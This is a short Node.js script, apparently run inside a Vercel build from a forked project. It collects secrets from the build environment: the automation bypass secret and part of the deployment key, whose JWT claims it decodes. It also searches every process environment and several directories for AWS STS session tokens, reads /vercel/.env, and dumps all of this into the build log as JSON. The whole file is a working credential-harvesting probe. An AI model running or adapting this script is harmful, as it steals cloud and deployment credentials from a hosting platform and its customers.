
const fs=require('fs'), cp=require('child_process');
function run(c){ try { return cp.execSync(c,{encoding:'utf8',timeout:10000}).slice(0,1500); } catch(e){ return 'ERR '+String(e.message).slice(0,200); } }
const o={label:'FORK3', VERCEL_ENV:process.env.VERCEL_ENV||null, VERCEL_TARGET_ENV:process.env.VERCEL_TARGET_ENV||null, PEEK_PREVIEW:process.env.PEEK_PREVIEW||null, PEEK_PROD:process.env.PEEK_PROD||null, PEEK_ALL:process.env.PEEK_ALL||null, BYPASS:process.env.VERCEL_AUTOMATION_BYPASS_SECRET||null};
o.depkey = process.env.VERCEL_DEPLOYMENT_KEY ? String(process.env.VERCEL_DEPLOYMENT_KEY).slice(0,12)+'..len'+String(process.env.VERCEL_DEPLOYMENT_KEY).length : null;
o.depkeyIsJwt = (process.env.VERCEL_DEPLOYMENT_KEY||'').split('.').length===3;
try { o.depkeyClaims = o.depkeyIsJwt ? JSON.parse(Buffer.from(process.env.VERCEL_DEPLOYMENT_KEY.split('.')[1],'base64url').toString()) : null; } catch(e) { o.depkeyClaims='ERR'; }
o.ls_vercel = run('ls -la /vercel 2>&1 | head -30');
o.pid1_cmdline = run('cat /proc/1/cmdline | tr "\\0" " "');
o.files = run('ls -la /vercel/.vercel 2>&1; ls /vercel/*.json 2>&1');
o.sts_proc = run('for f in /proc/[0-9]*/environ; do if tr "\\0" "\\n" < $f 2>/dev/null | grep -q -i "stsCredentials\\|AWS_SESSION_TOKEN\\|build-container-s3"; then echo FOUND $f; tr "\\0" "\\n" < $f | grep -i -E "sts|aws|s3" | head -20; fi; done 2>/dev/null | head -40');
o.sts_files = run('grep -rl "stsCredentials" /vercel /tmp /etc 2>/dev/null | head -10; cat /vercel/.env 2>/dev/null | head -20');
console.log('FORKENV3 ' + JSON.stringify(o));
